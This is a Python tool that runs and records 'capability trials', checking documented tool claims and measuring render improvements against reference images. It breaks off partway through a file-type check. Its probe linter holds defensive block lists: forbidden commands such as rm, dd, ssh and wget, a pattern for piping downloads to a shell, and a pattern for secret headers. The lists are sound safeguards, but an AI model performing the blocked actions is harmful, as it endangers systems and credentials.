#!/usr/bin/env python3
"""capability-trial.py — capability trials: does a tool do what its docs say, and did it raise the bar?

A capability on trial is a guess: "if agents use X, renders get measurably closer to their
northstar reference". This tool records the evidence for and against that guess, and reduces it
to one exit code. `change-ledger.py` owns the deadline: each trial has a change row whose test is
`check` on `capability-trial.py gate <id>`, so when the window ends the verdict is computed from
the evidence here. A failed or unproven trial becomes an ask to Sean. This tool removes nothing.

Doctrine (measured-visual-verdicts, change-evaluation, framework 12):
  - Only a measured result counts. This tool runs the probe or the comparison itself; a row a
    person or agent typed is refused by `validate`. "Unproven" is not a pass and not a failure.
  - A gain must beat the noise. A producer's gain is judged on the pre-registered primary metric
    against the spread of two or more baseline captures, and against a minimum effect.
  - A detector must detect. An instrument's evidence is a calibration: every planted defect must
    score clear of every benign variant.
  - A baseline may not drift to make a candidate look better (continuity with the last record).
  - Movement on the primary metric never hides a secondary metric that got worse.

Register: `02-shared-references/capability-trials.json` (one entry per trial: guess, role, the
          modes it serves, and its documented claims as runnable probes).
Ledger:   `06-context/capability-trials.jsonl`, append-only, one JSON object per line, written
          only by this tool. Row kinds: probe, impact, calibration, reference.

Roles and the evidence each needs before `gate` exits 0:
  producer     changes pixels. Needs an `impact` row with movement `improved` for every mode in
               `serves` (realtime, prerendered), and no latest row that regressed. A trial marked
               `motion: true` needs that evidence from a clip, not a still.
  instrument   measures. Needs a `calibration` row that passed.
  reference    supplies what a northstar row is judged against. Needs a `reference` row.
  fabrication  CAD, printing, electronics, building data. Outside the rendering bar: `gate`
               never exits 0; Sean decides.
Every role also needs its documented claims to hold: each claim that has a probe must pass on at
least one device. A probe that passed before and now passes on no device fails the trial. A probe
that has only ever failed is disputed, not a verdict: a check nobody has seen pass may be the thing
that is wrong, so the trial stays unproven until someone fixes the check or confirms the tool is
at fault.
A result counts only for the probe that produced it (`probe_sha` covers the command, its inputs
and its expectation), so editing a probe after a run resets that claim to unproven.

Removing a trial is Sean's decision. It moves the id from `trials` to `retired`
({date, decision: removed | kept-by-sean | merged, why}) so its ledger rows stay valid history.

Usage:
  python3 09-tools/capability-trial.py list [--status pilot|adopted] [--json]
  python3 09-tools/capability-trial.py cap <id>                      (one registry entry + its trial)
  python3 09-tools/capability-trial.py probe <id> [--claim C] [--python PATH] [--write] [--json]
  python3 09-tools/capability-trial.py impact --id <id> --project DIR --northstar ROW \\
      --mode realtime|prerendered --reference FILE|DIR --baseline A A2 [...] --candidate B [...] \\
      [--max-frames N] [--write] [--json]
  python3 09-tools/capability-trial.py calibrate --id <id> --metric-cmd '<json argv>' \\
      --value-re REGEX --reference FILE --benign F [...] --planted F [...] \\
      [--lower-is-worse] [--write] [--json]
  python3 09-tools/capability-trial.py reference --id <id> --project DIR --northstar ROW \\
      --mode realtime|prerendered --plate FILE --capture FILE [--write] [--json]
  python3 09-tools/capability-trial.py gate <id>
  python3 09-tools/capability-trial.py report [--json]
  python3 09-tools/capability-trial.py validate [--json]
  python3 09-tools/capability-trial.py --self-test

Probe placeholders: {tmp} {python} {png} {png2} {gltf} {stl} {obj}. A probe is an argv list run
with no shell, in a fresh temp directory. It never installs anything.

Exit: gate 0 holds · 1 failed (a claim that used to pass no longer does, or the measure got worse) ·
      2 unproven or outside the bar. Other commands: 0 ok · 1 refused or invalid · 2 usage or
      nothing could be measured.
Stdlib only. Image measures come from `03-skills/visual-prove-engine/vqa.py compare`, run as a
child process, so its numbers and its backend label are the ones recorded.
"""

from __future__ import annotations

import argparse
import base64
import hashlib
import json
import os
import platform
import re
import shutil
import signal
import struct
import subprocess
import sys
import tempfile
import zlib
from datetime import datetime, timedelta, timezone
from pathlib import Path
from typing import Callable, Optional

TOOLS = Path(__file__).resolve().parent
ROOT = TOOLS.parent
NAME = "capability-trial.py"
TRIALS_REL = "02-shared-references/capability-trials.json"
LOG_REL = "06-context/capability-trials.jsonl"
REGISTRY_REL = "02-shared-references/capability-registry.md"
CHANGE_LOG_REL = "06-context/change-ledger.jsonl"
VQA_REL = "03-skills/visual-prove-engine/vqa.py"
ROW_V = 1

SLUG = re.compile(r"^[a-z0-9][a-z0-9-]{0,62}$")
KINDS = {"cli", "mcp", "api", "library", "skill-pack", "prerequisite"}
ROLES = {"producer", "instrument", "reference", "fabrication"}
MODES = ("realtime", "prerendered")
STATUSES = {"pilot", "adopted"}
RESULTS = {"pass", "fail", "skipped", "error"}
MOVEMENTS = {"improved", "flat", "regressed", "rebaselined"}
RETIRE_DECISIONS = {"removed", "kept-by-sean", "merged"}
GPUS = {"none", "any", "nvidia", "apple"}
OSES = {"macos", "linux", "windows"}
MAGICS = {"png", "jpeg", "exr", "gltf", "glb", "stl", "step", "obj", "ply", "3mf", "json", "pdf", "mp4", "svg"}
# metric -> True when a lower value is closer to the reference
METRICS = {"flip_mean": True, "flip_p95": True, "delta_e_mean": True, "delta_e_p95": True, "ssim": False}
BAR_DEFAULT = {"primary_metric": "flip_mean", "noise_k": 2.0, "min_effect_rel": 0.05,
               "min_baseline_captures": 2, "max_baseline_noise_rel": 0.5,
               "window_days": {"pilot": 30, "adopted": 60}}
SHELLS = {"sh", "bash", "zsh", "dash", "ash", "ksh", "csh", "tcsh", "fish", "cmd", "powershell", "pwsh"}
# A probe names the tool it runs. Anything that only starts another program hides what runs.
WRAPPERS = {"env", "xargs", "nice", "nohup", "timeout", "time", "stdbuf", "busybox", "setsid", "command", "exec",
            "watch", "script", "start", "osascript", "doas", "sudo"}
INSTALLERS = {"pip", "pip3", "uv", "npm", "pnpm", "yarn", "bun", "brew", "apt", "apt-get", "dnf", "yum", "pacman",
              "winget", "choco", "scoop", "cargo", "conda", "mamba", "gem", "go"}
INSTALL_WORDS = {"install", "reinstall", "add", "i", "upgrade", "update", "sync", "tool", "get", "tap", "exec", "x",
                 "dlx", "create", "ci"}
FORBIDDEN_ARGV0 = {"rm", "rmdir", "mv", "dd", "chmod", "chown", "git", "ssh", "scp", "rsync", "wget", "uvx",
                   "bunx", "pipx", "docker", "podman"}
PY_INSTALL_MODULES = {"pip", "ensurepip", "venv", "pipx", "uv", "conda"}
SHELL_TOKENS = {"|", "||", "&&", ";", ">", ">>", "<", "2>", "&"}
# Text inside any argument (inline code included) that installs software or pipes a download to a shell.
INSTALL_TEXT = re.compile(r"\b(?:pip3?|npm|pnpm|yarn|brew|apt(?:-get)?|winget|choco|cargo|conda|gem)\s+"
                          r"(?:install|add|i)\b|\|\s*(?:sh|bash|zsh)\b", re.I)
# curl reads. Every flag a probe may pass is listed here; anything else is refused.
CURL_BOOL_SHORT = set("fsSLIgiNv")
CURL_VALUE_FLAGS = {"-m", "--max-time", "-A", "--user-agent", "-H", "--header", "-o", "--output", "-r", "--range",
                    "-D", "--dump-header", "-w", "--write-out", "--connect-timeout", "--retry", "--retry-delay",
                    "--retry-max-time"}
CURL_BOOL_LONG = {"--fail", "--fail-early", "--fail-with-body", "--silent", "--show-error", "--location", "--head",
                  "--globoff", "--compressed", "--get", "--http1.1", "--http2", "--tlsv1.2", "--no-progress-meter"}
CURL_PATH_FLAGS = {"-o", "--output", "-D", "--dump-header"}
SECRET_HEADER = re.compile(r"^\s*(?:authorization|x-api-key|api-key|cookie|x-auth-token)\s*:", re.I)
CURL_NET_EXITS = {5, 6, 7, 28, 35, 52, 56}
EXE_SUFFIXES = (".exe", ".cmd", ".bat", ".ps1")
PLACEHOLDERS = ("tmp", "python", "png", "png2", "gltf", "stl", "obj")
MISTYPED_PLACEHOLDERS = {"temp", "tmpdir", "tempdir", "py", "glb", "fixture", "image", "img"}
PROBE_TIMEOUT_MAX = 600
OUT_KEEP = 2_000_000  # bytes kept from each end of a stream; the middle of a very long log is dropped
# Output that means "the tool is not here", not "the tool is wrong". A probe that ENDS this way (the
# last line of stderr, or the shell's own "not found" exit code) is skipped: an absent tool must
# never count as a documented claim that failed. The same words earlier in a log prove nothing.
ABSENT_LAST_LINE = (
    (re.compile(r"No module named '?([\w.]+)"), "python module {}"),
    (re.compile(r"can't open file '?([^':]+)"), "{}"),
    (re.compile(r"npx canceled due to missing packages"), "npm package"),
)
ABSENT_EXITS = {127: "command not found", 9009: "command not found"}

TRIAL_KEYS = ({"name", "status", "kind", "role", "serves", "guess", "docs", "needs", "claims"},
              {"capability", "motion", "note"})
NEEDS_KEYS = ({"os", "gpu", "account", "paid", "app", "net"}, set())
CLAIM_KEYS = ({"id", "says", "source"}, {"probe", "expect", "manual"})
PROBE_KEYS = ({"run", "timeout_s"}, {"needs", "env", "stdin"})
PROBE_NEEDS_KEYS = (set(), {"cmd", "py", "node", "env", "path", "os", "gpu", "net"})
EXPECT_KEYS = (set(), {"exit", "stdout_re", "stderr_re", "file"})
STAMP = {"kind", "v", "ts", "id", "by", "surface", "family", "device"}
ROW_KEYS = {
    "probe": (STAMP | {"claim", "result", "os", "probe_sha"}, {"reason", "measured"}),
    "impact": (STAMP | {"project", "northstar", "northstar_sha", "mode", "medium", "reference_sha", "backend",
                        "primary", "baseline", "candidate", "movement"},
               {"noise", "delta", "threshold", "newly_worse", "frames", "anchor", "note"}),
    "calibration": (STAMP | {"metric_cmd", "value_re", "lower_is_worse", "reference_sha", "benign", "planted",
                             "separation", "margin", "misses", "result"}, set()),
    "reference": (STAMP | {"project", "northstar", "northstar_sha", "mode", "plate_sha", "capture_sha",
                           "backend", "distance"}, set()),
}


# ------------------------------------------------------------------------------ small helpers

def _now() -> datetime:
    return datetime.now(timezone.utc)


def _ts(dt: datetime) -> str:
    return dt.strftime("%Y-%m-%dT%H:%M:%SZ")


def _parse_ts(s) -> Optional[datetime]:
    try:
        return datetime.strptime(s, "%Y-%m-%dT%H:%M:%SZ").replace(tzinfo=timezone.utc)
    except (TypeError, ValueError):
        return None


def _sha_bytes(b: bytes) -> str:
    return hashlib.sha256(b).hexdigest()


def _sha_file(p: Path) -> str:
    h = hashlib.sha256()
    with p.open("rb") as fh:
        for block in iter(lambda: fh.read(1 << 20), b""):
            h.update(block)
    return h.hexdigest()


def _os_name() -> str:
    if sys.platform.startswith("win"):
        return "windows"
    return "macos" if sys.platform == "darwin" else "linux"


def _keys_ok(obj, spec: tuple[set, set], what: str) -> list[str]:
    if not isinstance(obj, dict):
        return [f"{what}: must be an object"]
    need, opt = spec
    missing, extra = need - set(obj), set(obj) - need - opt
    return ([f"{what}: missing {sorted(missing)}"] if missing else []) + \
           ([f"{what}: unknown key(s) {sorted(extra)}"] if extra else [])


def _detect(root: Path) -> dict:
    if str(TOOLS) not in sys.path:
        sys.path.insert(0, str(TOOLS))
    try:
        import profile_resolve as pr  # the one home for detect_surface / current_device
        det = pr.detect_surface(root=root)
        try:
            dev = str(pr.current_device(root=root).get("id") or "unknown")
        except Exception:  # noqa: BLE001
            dev = "unknown"
        return {"surface": det.get("acting_host") or "unknown", "family": det.get("family") or "unknown",
                "device": dev}
    except Exception:  # noqa: BLE001
        return {"surface": "unknown", "family": "unknown", "device": "unknown"}


def _stamp(kind: str, tid: str, root: Path, det: Optional[dict] = None) -> dict:
    return {"kind": kind, "v": ROW_V, "ts": _ts(_now()), "id": tid, "by": NAME, **(det or _detect(root))}


def _may_write() -> Optional[str]:
    if os.environ.get("GITHUB_ACTIONS"):
        return "refusing to write evidence from CI: evidence comes from a real run on a declared device"
    return None


# ------------------------------------------------------------------------------ register + ledger

def load_register(root: Path) -> dict:
    p = root / TRIALS_REL
    if not p.is_file():
        return {"spec_version": 1, "bar": dict(BAR_DEFAULT), "trials": {}}
    reg = json.loads(p.read_text(encoding="utf-8"))
    reg.setdefault("trials", {})
    reg["bar"] = {**BAR_DEFAULT, **(reg.get("bar") or {})}
    return reg


def read_rows(root: Path) -> list[tuple[int, str]]:
    p = root / LOG_REL
    if not p.is_file():
        return []
    return [(i, line) for i, line in enumerate(p.read_text(encoding="utf-8").splitlines(), 1) if line.strip()]


def load_rows(root: Path) -> list[dict]:
    out = []
    for _, line in read_rows(root):
        try:
            row = json.loads(line)
        except json.JSONDecodeError:
            continue
        if isinstance(row, dict):
            out.append(row)
    return out


def _append(root: Path, row: dict) -> None:
    p = root / LOG_REL
    p.parent.mkdir(parents=True, exist_ok=True)
    with p.open("a", encoding="utf-8") as fh:
        fh.write(json.dumps(row, ensure_ascii=False, sort_keys=True) + "\n")


def registry_caps(root: Path) -> Optional[dict]:
    """The capability block of capability-registry.md (first fenced json), or None when absent."""
    p = root / REGISTRY_REL
    if not p.is_file():
        return None
    m = re.search(r"```json\s*\n(.*?)\n```", p.read_text(encoding="utf-8"), re.S)
    if not m:
        return None
    try:
        return json.loads(m.group(1)).get("capabilities", {})
    except json.JSONDecodeError:
        return None


# ------------------------------------------------------------------------------ register validation

def lint_probe(probe: dict, where: str) -> list[str]:
    """A probe runs on a real machine: argv only, no shell, no install, no upload, no secret."""
    errs = _keys_ok(probe, PROBE_KEYS, where)
    if errs:
        return errs
    run = probe["run"]
    if not (isinstance(run, list) and run and all(isinstance(a, str) and a for a in run)):
        return [f"{where}: run must be a non-empty list of strings"]
    t = probe["timeout_s"]
    if not (isinstance(t, int) and 0 < t <= PROBE_TIMEOUT_MAX):
        errs.append(f"{where}: timeout_s must be 1..{PROBE_TIMEOUT_MAX}")
    argv0 = _argv0(run[0])
    lowered = [a.lower() for a in run]
    if argv0 in SHELLS:
        errs.append(f"{where}: no shell ({run[0]})")
    if argv0 in WRAPPERS:
        errs.append(f"{where}: {run[0]} only starts another program; a probe names the tool it runs")
    if argv0 in FORBIDDEN_ARGV0:
        errs.append(f"{where}: {run[0]} is not allowed in a probe")
    if any(a in SHELL_TOKENS for a in run):
        errs.append(f"{where}: shell syntax in argv (a probe is not run through a shell)")
    if (argv0 in INSTALLERS or re.fullmatch(r"pip[\d.]*", argv0)) and any(a in INSTALL_WORDS for a in lowered[1:]):
        errs.append(f"{where}: a probe never installs anything")
    if argv0 == "{python}" or re.fullmatch(r"python[\d.]*|py", argv0):
        for k, a in enumerate(lowered[:-1]):
            if a == "-m" and lowered[k + 1] in PY_INSTALL_MODULES:
                errs.append(f"{where}: a probe never installs anything (python -m {run[k + 1]})")
    if any(INSTALL_TEXT.search(a) for a in run):
        errs.append(f"{where}: an argument installs software or pipes a download to a shell")
    if argv0 == "npx":
        if len(run) < 2 or run[1] != "--no-install":
            errs.append(f"{where}: npx needs --no-install as its first argument (a probe never installs anything)")
        if any(a in ("-y", "--yes") or a.startswith("--yes=") for a in lowered):
            errs.append(f"{where}: npx --yes installs without asking")
    if argv0 == "curl":
        errs += _lint_curl(run, where)
    if "stdin" in probe and not isinstance(probe["stdin"], str):
        errs.append(f"{where}.stdin: must be a string")
    for a in run:
        for ph in re.findall(r"\{([a-z0-9]+)\}", a):
            if ph in MISTYPED_PLACEHOLDERS:
                errs.append(f"{where}: unknown placeholder {{{ph}}} (known: {', '.join(PLACEHOLDERS)})")
    needs = probe.get("needs", {})
    errs += _keys_ok(needs, PROBE_NEEDS_KEYS, f"{where}.needs")
    if isinstance(needs, dict):
        for k in ("cmd", "py", "node", "env", "path", "os"):
            v = needs.get(k, [])
            if not (isinstance(v, list) and all(isinstance(s, str) and s for s in v)):
                errs.append(f"{where}.needs.{k}: must be a list of strings")
        if "gpu" in needs and needs["gpu"] not in GPUS:
            errs.append(f"{where}.needs.gpu: one of {sorted(GPUS)}")
        if "net" in needs and not isinstance(needs["net"], bool):
            errs.append(f"{where}.needs.net: true or false")
    env = probe.get("env", {})
    if not (isinstance(env, dict) and all(isinstance(k, str) and isinstance(v, str) for k, v in env.items())):
        errs.append(f"{where}.env: must map names to strings")
    return errs


def _argv0(arg: str) -> str:
    """The program's bare name: no folder, lower case, no Windows launcher suffix."""
    name = arg.replace("\\", "/").rsplit("/", 1)[-1].lower()
    for suf in EXE_SUFFIXES:
        if name.endswith(suf):
            return name[:-len(suf)]
    return name


def _inside_tmp(value: str) -> bool:
    if value in ("-", "/dev/null", "NUL"):
        return True
    rest = value[len("{tmp}/"):] if value.startswith("{tmp}/") else value
    return bool(rest) and "{" not in rest and not Path(rest).is_absolute() and ".." not in Path(rest).parts \
        and not re.match(r"^[A-Za-z]:", rest)


def _lint_curl(run: list[str], where: str) -> list[str]:
    """curl may only read: an allow list of flags, output only inside {tmp}, no secret in a header."""
    errs, k = [], 1
    while k < len(run):
        a = run[k]
        k += 1
        if not a.startswith("-") or a == "-":
            continue  # the URL
        if a in CURL_VALUE_FLAGS:
            val = run[k] if k < len(run) else ""
            k += 1
            if a in CURL_PATH_FLAGS and not _inside_tmp(val):
                errs.append(f"{where}: curl {a} must write inside {{tmp}} (got {val!r})")
            if a in ("-H", "--header") and SECRET_HEADER.match(val):
                errs.append(f"{where}: a secret never goes in a probe (header {val.split(':')[0]!r})")
        elif a in CURL_BOOL_LONG or (not a.startswith("--") and set(a[1:]) <= CURL_BOOL_SHORT):
            continue
        else:
            errs.append(f"{where}: curl may only read; {a.split('=')[0]!r} is not on the allowed list")
    return errs


def lint_expect(expect, where: str) -> list[str]:
    errs = _keys_ok(expect, EXPECT_KEYS, where)
    if errs:
        return errs
    if not expect:
        return [f"{where}: must measure something (exit, stdout_re, stderr_re or file)"]
    if "exit" in expect and not isinstance(expect["exit"], int):
        errs.append(f"{where}.exit: must be a whole number")
    if expect.get("exit", 0) != 0 and not ({"stdout_re", "stderr_re", "file"} & set(expect)):
        errs.append(f"{where}: an expected failure exit must also match output or a file (many things exit non-zero)")
    for k in ("stdout_re", "stderr_re"):
        if k in expect:
            try:
                re.compile(expect[k])
            except (re.error, TypeError):
                errs.append(f"{where}.{k}: not a valid regular expression")
    f = expect.get("file")
    if f is not None:
        if not (isinstance(f, dict) and isinstance(f.get("path"), str) and f["path"]):
            errs.append(f"{where}.file: needs a path")
        else:
            if Path(f["path"]).is_absolute() or ".." in Path(f["path"]).parts:
                errs.append(f"{where}.file.path: must stay inside {{tmp}}")
            if set(f) - {"path", "min_bytes", "magic"}:
                errs.append(f"{where}.file: unknown key(s) {sorted(set(f) - {'path', 'min_bytes', 'magic'})}")
            if "magic" in f and f["magic"] not in MAGICS:
                errs.append(f"{where}.file.magic: one of {sorted(MAGICS)}")
            if "min_bytes" in f and not (isinstance(f["min_bytes"], int) and f["min_bytes"] >= 0):
                errs.append(f"{where}.file.min_bytes: a whole number, 0 or more")
    return errs


def validate_trial(tid: str, t: dict) -> list[str]:
    w = f"trial '{tid}'"
    if not SLUG.match(tid):
        return [f"{w}: id must be a slug (a-z, 0-9, '-')"]
    errs = _keys_ok(t, TRIAL_KEYS, w)
    if errs:
        return errs
    if t["status"] not in STATUSES:
        errs.append(f"{w}: status one of {sorted(STATUSES)}")
    if t["kind"] not in KINDS:
        errs.append(f"{w}: kind one of {sorted(KINDS)}")
    if t["role"] not in ROLES:
        errs.append(f"{w}: role one of {sorted(ROLES)}")
    serves = t["serves"]
    if not (isinstance(serves, list) and all(m in MODES for m in serves) and len(set(serves)) == len(serves)):
        errs.append(f"{w}: serves is a list drawn from {list(MODES)}")
    elif t["role"] != "fabrication" and not serves:
        errs.append(f"{w}: a {t['role']} must serve realtime, prerendered, or both")
    elif t["role"] == "fabrication" and serves:
        errs.append(f"{w}: fabrication sits outside the rendering bar; serves must be []")
    g = t["guess"]
    if not (isinstance(g, str) and g.startswith("If ") and 30 <= len(g) <= 400):
        errs.append(f"{w}: guess is one falsifiable sentence starting with 'If ' (30 to 400 characters)")
    if not (isinstance(t["docs"], str) and re.match(r"^https?://", t["docs"])):
        errs.append(f"{w}: docs must be a URL")
    if not (isinstance(t["name"], str) and t["name"].strip()):
        errs.append(f"{w}: name must not be empty")
    nerr = _keys_ok(t["needs"], NEEDS_KEYS, f"{w}.needs")
    errs += nerr
    if not nerr:
        n = t["needs"]
        if not (isinstance(n["os"], list) and n["os"] and set(n["os"]) <= OSES):
            errs.append(f"{w}.needs.os: a non-empty list from {sorted(OSES)}")
        if n["gpu"] not in GPUS:
            errs.append(f"{w}.needs.gpu: one of {sorted(GPUS)}")
        for k in ("account", "paid", "net"):
            if not isinstance(n[k], bool):
                errs.append(f"{w}.needs.{k}: true or false")
        if not isinstance(n["app"], str):
            errs.append(f"{w}.needs.app: a string")
    if "motion" in t and not isinstance(t["motion"], bool):
        errs.append(f"{w}: motion is true or false")
    if t.get("capability") is not None and not (isinstance(t["capability"], str) and SLUG.match(t["capability"])):
        errs.append(f"{w}: capability is a registry id or null")
    claims = t["claims"]
    if not (isinstance(claims, list) and claims):
        return errs + [f"{w}: needs at least one documented claim"]
    seen = set()
    for c in claims:
        cw = f"{w} claim '{c.get('id') if isinstance(c, dict) else '?'}'"
        cerr = _keys_ok(c, CLAIM_KEYS, cw)
        errs += cerr
        if cerr:
            continue
        if not SLUG.match(str(c["id"])) or c["id"] in seen:
            errs.append(f"{cw}: id must be a unique slug")
        seen.add(c["id"])
        if not (isinstance(c["says"], str) and len(c["says"].strip()) >= 12):
            errs.append(f"{cw}: says must quote or paraphrase the documentation")
        if not (isinstance(c["source"], str) and re.match(r"^https?://", c["source"])):
            errs.append(f"{cw}: source must be a URL")
        has_probe, has_manual = "probe" in c, "manual" in c
        if has_probe == has_manual:
            errs.append(f"{cw}: give a probe with an expect, or say why it is manual (exactly one)")
        elif has_probe:
            errs += lint_probe(c["probe"], f"{cw} probe")
            errs += lint_expect(c.get("expect"), f"{cw} expect") if "expect" in c else [f"{cw}: a probe needs an expect"]
        elif not (isinstance(c["manual"], str) and len(c["manual"].strip()) >= 12) or "expect" in c:
            errs.append(f"{cw}: manual needs a reason and no expect")
    return errs


def validate_row(row: dict, trials: dict, retired: Optional[dict] = None) -> list[str]:
    kind = row.get("kind")
    if kind not in ROW_KEYS:
        return [f"kind must be one of {sorted(ROW_KEYS)}"]
    errs = _keys_ok(row, ROW_KEYS[kind], kind)
    if errs:
        return errs
    if row["by"] != NAME:
        errs.append(f"by must be {NAME}: evidence is written by the tool, never typed")
    if row["v"] != ROW_V or not _parse_ts(row["ts"]):
        errs.append("v or ts is not valid")
    if row["id"] not in trials and row["id"] not in (retired or {}):
        return errs + [f"id '{row['id']}' is neither a trial nor a retired trial in the register"]
    if kind == "probe":
        # A row for a claim that was since edited or dropped is history, not an error: the gate
        # ignores it, because it matches results to the current probe by `probe_sha`.
        if row["result"] not in RESULTS - {"skipped"}:
            errs.append("result is pass, fail or error (a skipped probe is never recorded)")
        if not (isinstance(row["probe_sha"], str) and re.fullmatch(r"[0-9a-f]{16}", row["probe_sha"])):
            errs.append("probe_sha must be the 16-character hash the tool stamps")
        if row["result"] in ("pass", "fail") and not isinstance(row.get("measured"), dict):
            errs.append("a pass or fail must carry what was measured")
    elif kind == "impact":
        if row["movement"] not in MOVEMENTS:
            errs.append(f"movement one of {sorted(MOVEMENTS)}")
        if row["mode"] not in MODES or row["medium"] not in ("still", "clip"):
            errs.append("mode or medium is not valid")
        if row["primary"] not in METRICS:
            errs.append(f"primary one of {sorted(METRICS)}")
        for arm in ("baseline", "candidate"):
            a = row[arm]
            if not (isinstance(a, list) and a and all(isinstance(x, dict) and "sha" in x and "value" in x for x in a)):
                errs.append(f"{arm} must list measured captures")
    elif kind == "calibration":
        if row["result"] not in ("pass", "fail"):
            errs.append("result is pass or fail")
        for arm in ("benign", "planted"):
            a = row[arm]
            if not (isinstance(a, list) and a and all(isinstance(x, dict) and "sha" in x and "value" in x for x in a)):
                errs.append(f"{arm} must list measured files")
        if isinstance(row["planted"], list) and row["misses"] != sum(
                1 for x in row["planted"] if isinstance(x, dict) and not x.get("caught")):
            errs.append("misses does not match the planted list")
        if (row["result"] == "pass") != (row["misses"] == 0):
            errs.append("result does not match misses")
    return errs


def check(root: Path = ROOT) -> dict:
    """Structural validity of the register, the ledger, and their links. For workspace-harness."""
    fails: list[str] = []
    try:
        reg = load_register(root)
    except (json.JSONDecodeError, OSError) as exc:
        return {"trials": 0, "rows": 0, "failures": [f"{TRIALS_REL}: {exc}"]}
    trials = reg["trials"]
    if not isinstance(trials, dict):
        return {"trials": 0, "rows": 0, "failures": [f"{TRIALS_REL}: trials must be an object"]}
    bar = reg["bar"]
    if bar.get("primary_metric") not in METRICS:
        fails.append(f"bar.primary_metric one of {sorted(METRICS)}")
    for tid in sorted(trials):
        fails += validate_trial(tid, trials[tid])
    retired = reg.get("retired") or {}
    if not isinstance(retired, dict):
        fails.append("retired must be an object of id -> {date, decision, why}")
        retired = {}
    for rid, r in sorted(retired.items()):
        if rid in trials:
            fails.append(f"retired '{rid}' is still in trials: a trial is on trial or retired, never both")
        if not (isinstance(r, dict) and set(r) == {"date", "decision", "why"} and r["decision"] in RETIRE_DECISIONS
                and re.fullmatch(r"\d{4}-\d{2}-\d{2}", str(r["date"])) and len(str(r["why"]).strip()) >= 12):
            fails.append(f"retired '{rid}': needs date (YYYY-MM-DD), decision {sorted(RETIRE_DECISIONS)} and why")
    caps = registry_caps(root)
    if caps is not None:
        linked = {t["capability"]: tid for tid, t in trials.items() if isinstance(t, dict) and t.get("capability")}
        for cid, tid in sorted(linked.items()):
            if cid not in caps:
                fails.append(f"trial '{tid}': capability '{cid}' is not in the capability registry")
            elif caps[cid].get("status", "adopted") != trials[tid].get("status"):
                fails.append(f"trial '{tid}': status differs from registry capability '{cid}'")
        for cid, c in sorted(caps.items()):
            if c.get("status") == "pilot" and cid not in linked:
                fails.append(f"capability '{cid}' is a pilot with no trial (no claims, no deadline)")
    raw = read_rows(root)
    rows = 0
    for i, line in raw:
        try:
            row = json.loads(line)
        except json.JSONDecodeError:
            fails.append(f"{LOG_REL}:{i}: not JSON")
            continue
        rows += 1
        fails += [f"{LOG_REL}:{i}: {e}" for e in
                  (validate_row(row, trials, retired) if isinstance(row, dict) else ["not an object"])]
    cl = root / CHANGE_LOG_REL
    if cl.is_file() and trials:
        gated = set()
        for line in cl.read_text(encoding="utf-8").splitlines():
            try:
                r = json.loads(line)
            except json.JSONDecodeError:
                continue
            test = r.get("test") if isinstance(r, dict) else None
            if isinstance(test, dict) and test.get("tool") == f"09-tools/{NAME}" and test.get("args", [])[:1] == ["gate"]:
                gated.update(test.get("args", [])[1:2])
        for tid in sorted(set(trials) - gated):
            fails.append(f"trial '{tid}' has no change-ledger row (no deadline): add one with change-ledger.py")
    return {"trials": len(trials), "rows": rows, "failures": fails}


# ------------------------------------------------------------------------------ probes

def _png(w: int, h: int, pixel: Callable[[int, int], tuple[int, int, int]]) -> bytes:
    raw = b"".join(b"\x00" + bytes(c for x in range(w) for c in pixel(x, y)) for y in range(h))

    def chunk(tag: bytes, data: bytes) -> bytes:
        return struct.pack(">I", len(data)) + tag + data + struct.pack(">I", zlib.crc32(tag + data) & 0xFFFFFFFF)

    return (b"\x89PNG\r\n\x1a\n" + chunk(b"IHDR", struct.pack(">IIBBBBB", w, h, 8, 2, 0, 0, 0))
            + chunk(b"IDAT", zlib.compress(raw, 9)) + chunk(b"IEND", b""))


def _cube(fmt: str) -> str:
    v = [(x, y, z) for x in (0, 1) for y in (0, 1) for z in (0, 1)]
    quads = [(0, 1, 3, 2), (4, 6, 7, 5), (0, 4, 5, 1), (2, 3, 7, 6), (0, 2, 6, 4), (1, 5, 7, 3)]
    if fmt == "obj":
        return "".join(f"v {a} {b} {c}\n" for a, b, c in v) + "".join(
            f"f {a + 1} {b + 1} {c + 1} {d + 1}\n" for a, b, c, d in quads)
    out = ["solid cube"]
    for a, b, c, d in quads:
        for tri in ((a, b, c), (a, c, d)):
            out.append(" facet normal 0 0 0\n  outer loop")
            out += [f"   vertex {v[i][0]} {v[i][1]} {v[i][2]}" for i in tri]
            out.append("  endloop\n endfacet")
    return "\n".join(out + ["endsolid cube"]) + "\n"


def _gltf() -> str:
    buf = struct.pack("<9f", 0, 0, 0, 1, 0, 0, 0, 1, 0) + struct.pack("<3H", 0, 1, 2) + b"\x00\x00"
    uri = "data:application/octet-stream;base64," + base64.b64encode(buf).decode("ascii")
    return json.dumps({
        "asset": {"version": "2.0"}, "scene": 0, "scenes": [{"nodes": [0]}], "nodes": [{"mesh": 0}],
        "meshes": [{"primitives": [{"attributes": {"POSITION": 0}, "indices": 1}]}],
        "buffers": [{"uri": uri, "byteLength": len(buf)}],
        "bufferViews": [{"buffer": 0, "byteOffset": 0, "byteLength": 36, "target": 34962},
                        {"buffer": 0, "byteOffset": 36, "byteLength": 6, "target": 34963}],
        "accessors": [{"bufferView": 0, "componentType": 5126, "count": 3, "type": "VEC3",
                       "min": [0, 0, 0], "max": [1, 1, 0]},
                      {"bufferView": 1, "componentType": 5123, "count": 3, "type": "SCALAR"}]})


def make_fixtures(tmp: Path) -> dict[str, str]:
    """Small inputs a probe can point at. They live beside {tmp}, never inside it."""
    fx = tmp.parent / (tmp.name + "-fixtures")
    fx.mkdir(parents=True, exist_ok=True)
    (fx / "a.png").write_bytes(_png(64, 36, lambda x, y: (x * 4 % 256, y * 7 % 256, 96)))
    (fx / "b.png").write_bytes(_png(64, 36, lambda x, y: (x * 4 % 256, y * 7 % 256, 96 if (x + y) % 9 else 140)))
    (fx / "tri.gltf").write_text(_gltf(), encoding="utf-8")
    (fx / "cube.stl").write_text(_cube("stl"), encoding="utf-8")
    (fx / "cube.obj").write_text(_cube("obj"), encoding="utf-8")
    return {"png": str(fx / "a.png"), "png2": str(fx / "b.png"), "gltf": str(fx / "tri.gltf"),
            "stl": str(fx / "cube.stl"), "obj": str(fx / "cube.obj")}


def _fill(arg: str, subs: dict[str, str]) -> str:
    for k, v in subs.items():
        arg = arg.replace("{" + k + "}", v)
    return arg


def magic_ok(data: bytes, kind: str) -> bool:
    head = data[:64].lstrip()
    return {
        "png": data.startswith(b"\x89PNG\r\n\x1a\n"), "jpeg": data.startswith(b"\xff\xd8\xff"),
        "exr": data.startswith(b"\x76\x2f\x31\x01"), "glb": data.startswith(b"glTF"),
        "gltf": head.startswith(b"{"), "json": head.startswith((b"{", b"[")),
